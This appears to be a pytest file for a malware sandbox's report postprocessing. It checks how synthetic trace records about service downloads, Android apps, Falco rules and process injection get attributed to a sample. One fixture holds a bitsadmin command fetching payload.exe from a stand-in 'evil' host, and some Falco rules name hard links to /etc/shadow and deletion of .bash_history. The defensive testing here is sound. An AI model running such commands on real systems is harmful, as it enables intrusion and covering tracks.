        ftrace(0x20, 60, 1, "openat", DROPPED, image="/usr/sbin/cron", flags="577"),
        forked(0x21, 60, 900, "/usr/sbin/cron"), execs(0x22, 900, 60, DROPPED, None, "/usr/sbin/cron"),
        ftrace(0x23, 100, 1, "openat", DROPPED, flags="577"),
        forked(0x24, 1, 910, SYSTEMD, ppid=0), execs(0x25, 910, 1, "/usr/bin/true", "/usr/bin/true", SYSTEMD),
        forked(0x26, 100, 110, UBIN), execs(0x27, 110, 100, "/usr/bin/systemd-run", "/usr/bin/systemd-run true", UBIN)))
    assert sample == {100, 110} and lines == []


def test_a_sample_given_to_an_interpreter_does_not_make_the_interpreter_its_file(tmp_path):
    results = report_of(tmp_path, *linux_job(
        forked(0x20, 1, 200, SYSTEMD, ppid=0),
        execs(0x21, 200, 1, "/usr/bin/python3", "/usr/bin/python3 /home/u/Desktop/s.py", SYSTEMD),
        forked(0x22, 1, 220, SYSTEMD, ppid=0),
        execs(0x23, 220, 1, "/usr/bin/python3", "/usr/bin/python3 /usr/bin/networkd-dispatcher", SYSTEMD),
        sample="/usr/bin/python3", command_line="/usr/bin/python3 /home/u/Desktop/s.py"), os_=TargetOs.UBUNTU)
    assert pids(results) == {100, 200}


# --- 46: transfers a Windows service makes for the sample ----------------------------------------------

BITS_CLASS = "\\REGISTRY\\MACHINE\\SOFTWARE\\CLASSES\\CLSID\\{4991D34B-80A1-4291-83B6-3328366B9097}"


def service_started(uid, pid, name):
    """services.exe starting `name`'s host, and a connection of it, as in the job of 2026-12-24."""
    line = f"C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s {name}"
    return {**created(uid, 700, pid, "C:\\Windows\\System32\\svchost.exe", line), "PPID": 4}


def sends(uid, pid, ip, port, host=None, agent="", path="/x", image=SVCHOST):
    """socketmon's records of a connection and, over plain HTTP, of the request sent on it."""
    out = [{**rec("socketmon", uid, pid, ppid=700, method="TcpCreateAndConnectTcbRateLimitComplete", OwnerPID=pid,
                  Protocol="TCPv4", LocalIp="127.0.0.1", LocalPort=40000 + uid, RemoteIp=ip, RemotePort=port),
            "ProcessName": image}]
    if host:
        out.append({**rec("socketmon", uid + 1, pid, ppid=700, method="AfdSend", RemoteIp="(null)", RemotePort=0,
                          Value=f"GET {path} HTTP/1.1\r\nUser-Agent: {agent}\r\nHost: {host}\r\n\r\n"),
                    "ProcessName": image})
    return out


def opens(uid, pid, path):
    """The sample opening a path that is not there: the syscall and its result."""
    return [rec("syscall", uid, pid, method="NtCreateFile", Module="nt", Syscall=85, PreviousMode="User", FileName=path),
            rec("sysret", uid + 1, pid, method="NtCreateFile", Module="nt", Syscall=85, Ret="0xc0000034")]


SERVICES = (running(700, 4, VOLUME + "\\Windows\\System32\\services.exe"), running(710, 700, SVCHOST))


def test_what_a_service_fetches_for_the_sample_is_in_the_report_and_apart_where_nothing_says_for_whom(tmp_path):
    results = report_of(tmp_path, *launched(
        *SERVICES,
        # WebClient: the sample opens a path on the host, the service connects to it
        *opens(0x20, 130, "\\??\\UNC\\192.0.2.47@80\\DavWWWRoot\\nv46.txt"),
        service_started(0x22, 720, "WebClient"),
        *sends(0x23, 720, "192.0.2.47", 80, "192.0.2.47", "Microsoft-WebDAV-MiniRedir/10.0.22631", "/nv46.txt"),
        *sends(0x26, 720, "192.0.2.99", 80, "192.0.2.99", "Microsoft-WebDAV-MiniRedir/10.0.22631"),    # explorer's drive
        # BITS through COM: the URL is in no record
        rec("regmon", 0x30, 130, method="NtOpenKeyEx", Key=BITS_CLASS),
        service_started(0x31, 730, "BITS"),
        *sends(0x32, 730, "192.0.2.46", 80, "192.0.2.46", "Microsoft BITS/7.8", "/nv46-bits.bin"),
        # the guest's own: a probe, name resolution, discovery, a browser
        *sends(0x40, 710, "192.0.2.123", 80, "www.msftconnecttest.com", "Microsoft NCSI", "/connecttest.txt"),
        {**rec("socketmon", 0x42, 710, method="UdpSendMessages", OwnerPID=710, Protocol="UDPv4", LocalIp="172.16.1.1",
               RemoteIp="1.1.1.1", RemotePort=53), "ProcessName": SVCHOST},
        *sends(0x44, 50, "192.0.2.124", 443, image=SHELL),
        *sends(0x46, 130, "192.0.2.48", 80, "192.0.2.48", "own", "/own.bin", image=SAMPLE)))
    net = results["network"]
    assert [(f["dst"], f["process_id"], f.get("service")) for f in net["tcp"]] == [
        ("192.0.2.48", 130, None), ("192.0.2.47", 130, "WebClient (PID 720)")]
    assert [h["ip"] for h in net["hosts"]] == ["192.0.2.47", "192.0.2.48"]
    assert [(h["uri"], h["process_id"]) for h in net["http"]] == [
        ("http://192.0.2.48/own.bin", 130), ("http://192.0.2.47/nv46.txt", 130)]
    assert [(e["service"], e["process_id"], e["dst"], "note" in e, [q["uri"] for q in e["requests"]])
            for e in net["services"]] == [
        ("WebClient", 720, "192.0.2.99", False, ["http://192.0.2.99/x"]),
        ("BITS", 730, "192.0.2.46", True, ["http://192.0.2.46/nv46-bits.bin"]),
        ("NCSI", 710, "192.0.2.123", False, ["http://www.msftconnecttest.com/connecttest.txt"])]
    [entry] = results["incomplete"]
    assert "BITS" in entry["what"] and "192.0.2.46" in entry["what"]


def test_a_service_transfer_is_matched_by_name_where_all_names_have_one_address(tmp_path, monkeypatch):
    """FakeNet: every name is 192.0.2.123, and only the host of the request
    tells the sample's download from Windows Update's."""
    fake = "192.0.2.123"
    wire = [{"request": n, "type": "A", "answers": [{"type": "A", "data": fake}]}
            for n in ("dl.evil.example", "download.windowsupdate.com")]
    monkeypatch.setattr(modules, "read_pcap", lambda path, results: {
        **{k: [] for k in ("icmp", "tls", "smtp", "irc", "dead_hosts", "udp")}, "dns": wire,
        "domains": [{"domain": d["request"], "ip": fake} for d in wire], "hosts": [{"ip": fake, "ports": [80]}],
        "tcp": [{"src": "172.16.1.1", "sport": 1, "dst": fake, "dport": 80}],
        "http": [{"uri": "http://download.windowsupdate.com/x", "dst": fake}]})
    command = "bitsadmin /transfer j http://dl.evil.example/payload.exe C:\\Users\\u\\p.exe"
    results = report_of(tmp_path, *launched(
        *SERVICES, created(0x20, 130, 140, "C:\\Windows\\System32\\bitsadmin.exe", command),
        protects(0x21, 140, 700, ppid=130, image=VOLUME + "\\Windows\\System32\\bitsadmin.exe"),
        service_started(0x31, 730, "BITS"),
        *sends(0x32, 730, fake, 80, "download.windowsupdate.com", "Microsoft BITS/7.8"),
        *sends(0x34, 730, fake, 80, "dl.evil.example", "Microsoft BITS/7.8", "/payload.exe")))
    net = results["network"]
    assert [h["uri"] for h in net["http"]] == ["http://dl.evil.example/payload.exe"]
    assert [d["request"] for d in net["dns"]] == [d["domain"] for d in net["domains"]] == ["dl.evil.example"]
    assert [(f["dst"], f["service"]) for f in net["tcp"]] == [(fake, "BITS (PID 730)")]
    assert [e["host"] for e in net["services"]] == ["download.windowsupdate.com"]


def test_a_job_without_service_transfers_says_nothing_of_them(tmp_path):
    before = [service_started(0x01, 730, "BITS"), *sends(0x02, 730, "192.0.2.46", 80, "192.0.2.46", "Microsoft BITS/7.8")]
    results = report_of(tmp_path, *SERVICES, *before, *launched(
        *sends(0x46, 130, "192.0.2.48", 80, "192.0.2.48", "own", image=SAMPLE)))
    assert "services" not in results["network"] and "incomplete" not in results     # BITS was done before the sample
    assert [h["ip"] for h in results["network"]["hosts"]] == ["192.0.2.48"]


# --- 21: a list longer than the page reads ------------------------------------------------------------

def test_a_list_too_long_for_the_page_keeps_what_matters_and_says_it_was_cut(tmp_path):
    def opened(uid, name):
        return ftrace(uid, 100, 1, "openat", name, flags="577")
    junk = [opened(0x100 + i, f"/home/u/j/{i:05d}") for i in range(20_000)]
    results = report_of(tmp_path, *linux_job(
        *junk[:12_000], opened(0x20000, "/etc/cron.d/in-between"), *junk[12_000:], opened(0x20001, "/home/u/zz-last")),
        os_=TargetOs.UBUNTU)
    written = json.loads((tmp_path / "job" / "cape_results.json").read_text())
    files = written["behavior"]["summary"]["write_files"]
    assert len(files) == 20_000                                     # what the platform reads of a list
    assert files[0] == "/home/u/j/00000" and files[-1] == "/home/u/zz-last" and "/etc/cron.d/in-between" in files
    [own] = written["behavior"]["summary"]["by_process"].values()
    assert own["write_files"] == files
    said = {e["what"]: (e["limit"], e["count"]) for e in written["incomplete"]}
    assert said["the list behavior.summary.write_files: 20,002 entries"] == (20_000, 2)
    left_out = set(results["behavior"]["summary"]["write_files"]) - set(files)
    timeline = "\n".join(line if isinstance(line, str) else line.decode() for line in _timeline(tmp_path / "job"))
    assert len(left_out) == 2 and all(name in timeline for name in left_out)


def test_a_report_of_ordinary_size_is_written_as_it_is():
    from sandboxd.postprocessing.plugins.cape_plugin.shorten import MAX_ITEMS, shortened
    doc = {"behavior": {"summary": {"files": [f"C:\\d\\{i}" for i in range(MAX_ITEMS)]}}, "network": {"tcp": []}}
    assert shortened(doc) == doc and "incomplete" not in shortened(doc)


# --- 51: an APK's own process (Android) -----------------------------------------------------------------

ZYGOTE, PACKAGE = "/system/bin/app_process64", "com.example.invoice"


def app_record(uid, pid, ppid, user, plugin="filetracer", method="do_syscall_64", image=ZYGOTE, **kw):
    return {**linux(plugin, uid, pid, ppid, image, method, **kw), "UserId": user}


def apk_job(tmp_path, *records, component=PACKAGE + "/.Main"):
    """Built by hand: there is no Android guest on the test host. sandboxd
    injects `am start`, and zygote forks the application for it."""
    job = tmp_path / "job"
    job.mkdir(parents=True)
    if component:
        (job / "launch-component").write_text(component + "\n")
    return cape(write_trace(
        job, {"Plugin": "inject", "TimeStamp": "1000.0", "Method": "execproc", "Status": "Success", "InjectedPid": 5100},
        running(1, 0, "/system/bin/init"), running(312, 1, ZYGOTE), running(5100, 1, "/system/bin/am"), *records),
        os_=TargetOs.ANDROID)


@pytest.mark.parametrize("known_by", ("its data directory", "its main thread's name", "neither"))
def test_the_application_an_apk_job_started_is_the_sample(tmp_path, known_by):
    home = {"its data directory": f"/data/user/0/{PACKAGE}/files/a", "its main thread's name": "/dev/ashmem",
            "neither": "/dev/ashmem"}[known_by]
    thread = {"its main thread's name": "example.invoice"}.get(known_by, "main")
    results = apk_job(
        tmp_path,
        forked(0x10, 5100, 5101, "/system/bin/am"), execs(0x11, 5101, 5100, "/system/bin/cmd"),
        forked(0x20, 312, 5120, ZYGOTE),
        app_record(0x21, 5120, 312, 10123, Syscall="openat", FileName=home, ThreadName=thread, flags="577"),
        app_record(0x22, 5120, 312, 10123, Syscall="openat", FileName="/sdcard/by-the-app", flags="577"),
        app_record(0x23, 5120, 312, 10123, "unixsocketmon", "connect", Type="AF_INET", Protocol="TCP",
                   RemoteIp="203.0.113.7", RemotePort=443),
        forked(0x24, 5120, 5121, ZYGOTE, ppid=312), execs(0x25, 5121, 5120, "/system/bin/sh", image=ZYGOTE),
        # its second process, forked by zygote too, under its uid
        forked(0x26, 312, 5130, ZYGOTE),
        app_record(0x27, 5130, 312, 10123, Syscall="openat", FileName="/sdcard/by-its-service", flags="577"),
        # the guest's own: another application, the system server reading the
        # package, and installd preparing its directory
        forked(0x30, 312, 5140, ZYGOTE),
        app_record(0x31, 5140, 312, 10055, Syscall="openat", FileName="/sdcard/by-the-launcher", ThreadName="ndroid.launcher",
                   flags="577"),
        app_record(0x32, 5140, 312, 10055, "unixsocketmon", "connect", Type="AF_INET", Protocol="TCP",
                   RemoteIp="198.51.100.20", RemotePort=443),
        forked(0x33, 312, 5150, ZYGOTE),
        app_record(0x34, 5150, 312, 1000, Syscall="openat", FileName=f"/data/user/0/{PACKAGE}/cache", flags="577"),
        app_record(0x35, 400, 1, 0, image="/system/bin/installd", Syscall="openat",
                   FileName=f"/data/user/0/{PACKAGE}/x", flags="577"))
    files = results["behavior"]["summary"]["write_files"]
    assert "/sdcard/by-the-launcher" not in files and f"/data/user/0/{PACKAGE}/cache" not in files
    if known_by == "neither":
        assert pids(results) == {5100, 5101} and results["trace_split"]["followed"] == []
        assert PACKAGE in results["incomplete"][0]["what"]
        return
    assert "incomplete" not in results
    assert pids(results) == {5100, 5101, 5120, 5121, 5130}
    assert {"/sdcard/by-the-app", "/sdcard/by-its-service"} <= set(files)
    assert [(f["dst"], f["process_id"]) for f in results["network"]["tcp"]] == [("203.0.113.7", 5120)]
    lines = {p["process_id"]: p["environ"].get("CommandLine") for p in results["behavior"]["processes"]}
    assert lines[5120] == lines[5130] == PACKAGE


def test_without_a_component_no_application_is_the_sample(tmp_path):
    """A native sample on Android: zygote's children are the guest's."""
    results = apk_job(
        tmp_path, forked(0x20, 312, 5120, ZYGOTE),
        app_record(0x21, 5120, 312, 10123, Syscall="openat", FileName=f"/data/user/0/{PACKAGE}/f", flags="577"),
        component=None)
    assert 5120 not in pids(results) and results["trace_split"]["followed"] == []


# --- 41: Falco and a path spelled another way ------------------------------------------------------------

HERE_FD = "0xffffff9c"      # AT_FDCWD


@pytest.mark.parametrize("call, old, cwd, opened, alerts", (
    ("link", "/etc/shadow", None, None, 1),
    ("link", "shadow", "/etc", None, 1),
    ("linkat", "../etc/shadow", "/tmp", None, 1),
    ("linkat", "shadow", None, "/etc", 1),                  # by a descriptor of the directory
    ("link", "/etc//shadow", None, None, 1),
    ("link", "/tmp/../etc/./shadow", None, None, 1),
    ("linkat", "../etc/shadow", "/srv/www/a", None, 0),     # /srv/www/etc/shadow
    ("link", "hostname", "/etc", None, 0),
    ("linkat", "shadow", None, "/srv", 0),
    ("link", "shadow", None, None, "undetermined")))        # from a directory nobody saw
def test_a_hard_link_to_a_sensitive_file_alerts_however_it_is_spelled(tmp_path, call, old, cwd, opened, alerts):
    from sandboxd.tests import test_falco as f
    number = {"link": 86, "linkat": 265}[call]
    arguments = {"oldpath": old, "newpath": "/tmp/s"}
    if call == "linkat":
        arguments.update(olddirfd="0x3" if opened else HERE_FD, newdirfd=HERE_FD, flags="0x0")
    calls, returns = [f.syscall(0x32, 101, 100, call, number, **arguments)], [f.sysret(0x33, 101, 100, call, number, 0)]
    if opened:
        calls.insert(0, f.syscall(0x30, 101, 100, "openat", 257, dirfd=HERE_FD, pathname=opened, flags="0x10000", mode="0x0"))
        returns.insert(0, f.sysret(0x31, 101, 100, "openat", 257, 3))
    procmon = f.shell_and_cat()
    if not cwd:
        for record in procmon:                              # nor does the exec's PWD say
            record.pop("Environment", None)
    job = f.job(tmp_path, procmon=procmon, syscalls=calls, sysrets=returns)
    f.jsonl(job / "filetracer.log", [{
        **f.common("filetracer", 101, 100, 0x32), "Method": "do_syscall_64", "Syscall": call, "FileName": old,
        "newpath": "/tmp/s", **({"Cwd": cwd} if cwd else {})}])
    result, _ = f.evaluate(job, [{      # the stable rule's own condition
        "rule": "hard link", "condition": "evt.type in (link, linkat) and evt.arg.oldpath in (/etc/shadow, /etc/sudoers)"}])
    if alerts == "undetermined":
        assert result.alerts == [] and result.outcomes["hard link"].undetermined == 1
    else:
        assert len(result.alerts) == alerts


def test_a_symlinks_target_and_an_unresolvable_name_stay_as_they_were_given(tmp_path):
    from sandboxd.tests import test_falco as f
    job = f.job(tmp_path, procmon=f.shell_and_cat(), syscalls=[
        f.syscall(0x30, 101, 100, "symlink", 88, target="../etc/shadow", linkpath="/tmp/l"),
        f.syscall(0x32, 101, 100, "unlink", 87, pathname=".bash_history")],
        sysrets=[f.sysret(0x31, 101, 100, "symlink", 88, 0), f.sysret(0x33, 101, 100, "unlink", 87, 0)])
    result, _ = f.evaluate(job, [
        {"rule": "text", "condition": "evt.type = symlink and evt.arg.target = ../etc/shadow"},
        {"rule": "history", "condition": "evt.type = unlink and evt.arg.path endswith ash_history"}])
    assert sorted(a["rule"] for a in result.alerts) == ["history", "text"]


@pytest.mark.parametrize("current", [4, 50])
def test_a_connection_whose_owner_is_not_known_is_nobodys(tmp_path, current):
    """Windows made it in System or in another process: neither that one's, nor an address that only the guest's own used."""
    def connects(uid, pid, owner, ip, image):
        return {**rec("socketmon", uid, pid, ppid=4, method="TcpCreateAndConnectTcbRateLimitComplete", Owner=None if owner is None else image, OwnerPID=owner,
                      Protocol="TCPv4", LocalIp="127.0.0.1", LocalPort=uid, RemoteIp=ip, RemotePort=443), "ProcessName": image}
    asked = {**rec("socketmon", 0x1a, 130, method="AfdConnect", RemoteIp="192.0.2.81", RemotePort=443), "ProcessName": SAMPLE}
    results = report_of(tmp_path, *launched(asked, connects(0x1b, current, None, "192.0.2.81", SHELL), connects(0x1c, current, None, "192.0.2.82", SHELL),
                                            connects(0x1d, current, 130, "192.0.2.83", SAMPLE), connects(0x1e, 50, 50, "192.0.2.84", SHELL)))
    assert {(f["dst"], f["process_id"]) for f in results["network"]["tcp"]} == {("192.0.2.81", 130), ("192.0.2.83", 130)}
    [entry] = [e for e in results["incomplete"] if "TCP connections" in e["what"]]
    assert entry["count"] == 2


# --- 50: what a process did before the sample was in it ----------------------------------------------------

def test_a_process_the_sample_took_over_is_the_samples_from_then_on_only(tmp_path):
    def connects_to(uid, ip):
        return {**rec("socketmon", uid, 50, ppid=4, method="TcpCreateAndConnectTcbRateLimitComplete", OwnerPID=50,
                      Protocol="TCPv4", LocalIp="172.16.1.1", LocalPort=uid, RemoteIp=ip, RemotePort=443),
                "ProcessName": SHELL}
    results = report_of(tmp_path, *launched(
        key_set(0x1a, 50, "ExplorersOwn"), connects_to(0x1b, "192.0.2.80"), protects(0x1c, 50, 77, ppid=4, image=SHELL),
        open_thread(0x20, 130, "0xdc", 77), *service(0x21, 130, "NtSetContextThread", ThreadHandle="0xdc"),
        key_set(0x30, 50, "ByTheSampleInExplorer"), connects_to(0x31, "203.0.113.7")))
    [entry] = results["trace_split"]["followed"]
    explorer = next(p for p in results["behavior"]["processes"] if p["process_id"] == 50)
    assert explorer["sample_since"] == entry["time"]
    assert "ByTheSampleInExplorer" in keys_written(results) and "ExplorersOwn" not in keys_written(results)
    assert [f["dst"] for f in results["network"]["tcp"]] == ["203.0.113.7"]
    assert [e["ip"] for e in results["behavior"]["network_map"]["endpoint_map"]] == ["203.0.113.7"]
    assert not any("192.0.2.80" in str(line) or "ExplorersOwn" in str(line) for line in _timeline(tmp_path / "job"))


def test_a_process_taken_over_that_did_nothing_more_is_still_listed(tmp_path):
    results = report_of(tmp_path, *launched(
        key_set(0x1a, 50, "ExplorersOwn"), protects(0x1c, 50, 77, ppid=4, image=SHELL),
        open_thread(0x20, 130, "0xdc", 77), *service(0x21, 130, "NtSetContextThread", ThreadHandle="0xdc")))
    written = json.loads((tmp_path / "job" / "cape_results.json").read_text())
    assert {p["process_id"]: p["call_count"] for p in written["behavior"]["processes"]}[50] == 0
    assert "ExplorersOwn" not in keys_written(results)
